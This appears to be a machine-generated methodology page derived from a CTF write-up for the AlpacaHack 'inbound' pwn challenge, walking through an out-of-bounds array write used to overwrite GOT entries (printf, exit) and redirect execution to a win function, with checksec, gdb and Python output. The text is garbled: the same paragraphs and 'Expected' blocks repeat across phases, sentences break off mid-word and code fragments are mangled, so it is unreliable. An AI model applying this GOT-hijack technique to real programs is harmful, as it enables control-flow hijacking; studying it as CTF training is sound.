# inbound

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5591EA521BDDDCFE`
> Repository: siunam321/CTF-Writeups
> Original path: AlpacaHack-Round-6-Pwn/inbound/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/AlpacaHack-Round-6-Pwn/inbound/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

57 solves / 128 points Author: @ptr-yudai Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

57 solves / 128 points Author: @ptr-yudai Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for inbound and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

python, pwntools, gdb, checksec, objdump, file

## Phases

### enumeration: Enumeration

In this challenge, we can download a file: inbound/inbound: As we can see, this inbound binary is an ELF 64-bit executable. Memory protection: RELRO: Partial RELRO, which means the GOT table can be overwritten Stack: No canary, which means we don't need to worry about leaking the canary NX: NX enabled, which means the stack is not executable PIE: No PIE, which means the base address is fixed (0x400000) Let's try to run it! In here, we can enter an index number. Let's try 1: Then, we can enter a

```bash
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound)-[2024.11.04|11:52:43(HKT)]
└> file inbound.tar.gz
inbound.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 30720
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound)-[2024.11.04|11:52:45(HKT)]
└> tar xvfz inbound.tar.gz
inbound/
inbound/inbound
inbound/Dockerfile
inbound/main.c
inbound/compose.yml
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound/inbound)-[2024.11.04|11:53:22(HKT)]
└> pwn checksec ./inbound 
[...]
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
...
int slot[10];
[...]
int main() {
  int index, value;
  [...]
  printf("index: ");
  scanf("%d", &index);
  if (index >= 10) {
    puts("[-] out-of-bounds");
    exit(1);
  }

  printf("value: ");
  scanf("%d", &value);

  slot[index] = value;

  for (int i = 0; i  gdb ./inbound     
[...]
gef➤
...
gef➤  disassemble main 
Dump of assembler code for function main:
[...]
   0x000000000040133d :	mov    eax,0x0
   0x0000000000401342 :	call   0x4010b0 
   [...]
gef➤  b *main+268
Breakpoint 1 at 0x40133d
...
gef➤  r
[...]
index: 0
value: 1337

Breakpoint 1, 0x000000000040133d in main ()
[...]
...
gef➤  info variables slot
[...]
0x0000000000404060  slot
...
gef➤  r
[...]
index: -1
value: 1337

Breakpoint 1, 0x000000000040133d in m

### enumeration: Enumeration (command 2)

In this challenge, we can download a file: inbound/inbound: As we can see, this inbound binary is an ELF 64-bit executable. Memory protection: RELRO: Partial RELRO, which means the GOT table can be overwritten Stack: No canary, which means we don't need to worry about leaking the canary NX: NX enabled, which means the stack is not executable PIE: No PIE, which means the base address is fixed (0x400000) Let's try to run it! In here, we can enter an index number. Let's try 1: Then, we can enter a

```bash
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound)-[2024.11.04|11:53:18(HKT)]
└> cd inbound
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound/inbound)-[2024.11.04|11:53:20(HKT)]
└> file inbound
inbound: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=9e9920e6eb161f0ee40de853d38ffad7488f06e7, for GNU/Linux 3.2.0, not stripped
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound/inbound)-[2024.11.04|11:53:22(HKT)]
└> pwn checksec ./inbound 
[...]
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
...
int slot[10];
[...]
int main() {
  int index, value;
  [...]
  printf("index: ");
  scanf("%d", &index);
  if (index >= 10) {
    puts("[-] out-of-bounds");
    exit(1);
  }

  printf("value: ");
  scanf("%d", &value);

  slot[index] = value;

  for (int i = 0; i  gdb ./inbound     
[...]
gef➤
...
gef➤  disassemble main 
Dump of assembler code for function main:
[...]
   0x000000000040133d :	mov    eax,0x0
   0x0000000000401342 :	call   0x4010b0 
   [...]
gef➤  b *main+268
Breakpoint 1 at 0x40133d
...
gef➤  r
[...]
index: 0
value: 1337

Breakpoint 1, 0x000000000040133d in main ()
[...]
...
gef➤  info variables slot
[...]
0x0000000000404060  slot
...
gef➤  r
[...]
index: -1
value: 1337

Breakpoint 1, 0x000000000040133d in m

### enumeration: Enumeration (command 3)

In this challenge, we can download a file: inbound/inbound: As we can see, this inbound binary is an ELF 64-bit executable. Memory protection: RELRO: Partial RELRO, which means the GOT table can be overwritten Stack: No canary, which means we don't need to worry about leaking the canary NX: NX enabled, which means the stack is not executable PIE: No PIE, which means the base address is fixed (0x400000) Let's try to run it! In here, we can enter an index number. Let's try 1: Then, we can enter a

```bash
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound/inbound)-[2024.11.04|11:54:28(HKT)]
└> ./inbound
index:
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound/inbound)-[2024.11.04|11:53:22(HKT)]
└> pwn checksec ./inbound 
[...]
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
...
int slot[10];
[...]
int main() {
  int index, value;
  [...]
  printf("index: ");
  scanf("%d", &index);
  if (index >= 10) {
    puts("[-] out-of-bounds");
    exit(1);
  }

  printf("value: ");
  scanf("%d", &value);

  slot[index] = value;

  for (int i = 0; i  gdb ./inbound     
[...]
gef➤
...
gef➤  disassemble main 
Dump of assembler code for function main:
[...]
   0x000000000040133d :	mov    eax,0x0
   0x0000000000401342 :	call   0x4010b0 
   [...]
gef➤  b *main+268
Breakpoint 1 at 0x40133d
...
gef➤  r
[...]
index: 0
value: 1337

Breakpoint 1, 0x000000000040133d in main ()
[...]
...
gef➤  info variables slot
[...]
0x0000000000404060  slot
...
gef➤  r
[...]
index: -1
value: 1337

Breakpoint 1, 0x000000000040133d in m

### exploitation: Exploitation

Hmm... Now we can leverage the out-of-bounds write vulnerable to overwrite an address's value. But where should we overwrite to? Since the binary doesn't have GOT protection (Partial RELRO), we can try to hijack a GOT function to the win function address. In the debugging session, we can enter got command to see all the GOT functions: Now you might ask: "Which GOT function should we hijack?" Because the main function only executes once, we have to hijack functions that are going to be used right

```bash
┌[siunam♥Mercury]-(~/ctf/AlpacaHack-Round-6-(Pwn)/inbound/inbound)-[2024.11.04|12:59:37(HKT)]
└> objdump -d inbound | grep 'win'
00000000004011d6 :
```

**Expected:** gef➤  got
[...]
GOT protection: Partial RelRO | GOT functions: 6
 
[0x404000] puts@GLIBC_2.2.5  →  0x401030
[0x404008] setbuf@GLIBC_2.2.5  →  0x7ffff7e3f2c0
[0x404010] printf@GLIBC_2.2.5  →  0x7ffff7e135b0
[0x404018] execve@GLIBC_2.2.5  →  0x401060
[0x404020] __isoc99_scanf@GLIBC_2.7  →  0x7ffff7e13150
[0x404028] exit@GLIBC_2.2.5  →  0x401080
...
int main() {
  [...]
  slot[index] = value;

  for (int i = 0; i  python3
[...]
>>> slot = 0x404060
>>> (0x404010 - slot) // 4
-20
...
gef➤  r
[...]
index: -20
value: 4198870

Breakpoint 1, 0x000000000040133d in main ()
[...]
gef➤  x/gx 0x404010
0x404010 :	0x00007fff004011d6
...
gef➤  got
[...]
[0x404028] exit@GLIBC_2.2.5  →  0x401080
...
gef➤  r
[...]
index: -14
value: 4198870

Breakpoint 1, 0x000000000040133d in main ()
[...]
gef➤  x/gx 0x404028
0x404028 :	0x00000000004011d6
gef➤  c
Continuing.
slot[0] = 0
[...]
/bin/cat: /flag.txt: No such file or directory
...
┌[siunam♥Merc

### exploitation: Exploitation (command 2)

Hmm... Now we can leverage the out-of-bounds write vulnerable to overwrite an address's value. But where should we overwrite to? Since the binary doesn't have GOT protection (Partial RELRO), we can try to hijack a GOT function to the win function address. In the debugging session, we can enter got command to see all the GOT functions: Now you might ask: "Which GOT function should we hijack?" Because the main function only executes once, we have to hijack functions that are going to be used right

```bash
>>> 0x4011d6
4198870
```

**Expected:** gef➤  got
[...]
GOT protection: Partial RelRO | GOT functions: 6
 
[0x404000] puts@GLIBC_2.2.5  →  0x401030
[0x404008] setbuf@GLIBC_2.2.5  →  0x7ffff7e3f2c0
[0x404010] printf@GLIBC_2.2.5  →  0x7ffff7e135b0
[0x404018] execve@GLIBC_2.2.5  →  0x401060
[0x404020] __isoc99_scanf@GLIBC_2.7  →  0x7ffff7e13150
[0x404028] exit@GLIBC_2.2.5  →  0x401080
...
int main() {
  [...]
  slot[index] = value;

  for (int i = 0; i  python3
[...]
>>> slot = 0x404060
>>> (0x404010 - slot) // 4
-20
...
gef➤  r
[...]
index: -20
value: 4198870

Breakpoint 1, 0x000000000040133d in main ()
[...]
gef➤  x/gx 0x404010
0x404010 :	0x00007fff004011d6
...
gef➤  got
[...]
[0x404028] exit@GLIBC_2.2.5  →  0x401080
...
gef➤  r
[...]
index: -14
value: 4198870

Breakpoint 1, 0x000000000040133d in main ()
[...]
gef➤  x/gx 0x404028
0x404028 :	0x00000000004011d6
gef➤  c
Continuing.
slot[0] = 0
[...]
/bin/cat: /flag.txt: No such file or directory
...
┌[siunam♥Merc

### exploitation: Exploitation (command 3)

Hmm... Now we can leverage the out-of-bounds write vulnerable to overwrite an address's value. But where should we overwrite to? Since the binary doesn't have GOT protection (Partial RELRO), we can try to hijack a GOT function to the win function address. In the debugging session, we can enter got command to see all the GOT functions: Now you might ask: "Which GOT function should we hijack?" Because the main function only executes once, we have to hijack functions that are going to be used right

Documented artifact:
>>> (0x404028 - slot) // 4
-14

**Expected:** gef➤  got
[...]
GOT protection: Partial RelRO | GOT functions: 6
 
[0x404000] puts@GLIBC_2.2.5  →  0x401030
[0x404008] setbuf@GLIBC_2.2.5  →  0x7ffff7e3f2c0
[0x404010] printf@GLIBC_2.2.5  →  0x7ffff7e135b0
[0x404018] execve@GLIBC_2.2.5  →  0x401060
[0x404020] __isoc99_scanf@GLIBC_2.7  →  0x7ffff7e13150
[0x404028] exit@GLIBC_2.2.5  →  0x401080
...
int main() {
  [...]
  slot[index] = value;

  for (int i = 0; i  python3
[...]
>>> slot = 0x404060
>>> (0x404010 - slot) // 4
-20
...
gef➤  r
[...]
index: -20
value: 4198870

Breakpoint 1, 0x000000000040133d in main ()
[...]
gef➤  x/gx 0x404010
0x404010 :	0x00007fff004011d6
...
gef➤  got
[...]
[0x404028] exit@GLIBC_2.2.5  →  0x401080
...
gef➤  r
[...]
index: -14
value: 4198870

Breakpoint 1, 0x000000000040133d in main ()
[...]
gef➤  x/gx 0x404028
0x404028 :	0x00000000004011d6
gef➤  c
Continuing.
slot[0] = 0
[...]
/bin/cat: /flag.txt: No such file or directory
...
┌[siunam♥Merc

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `AlpacaHack-Round-6-Pwn/inbound/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/AlpacaHack-Round-6-Pwn/inbound/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
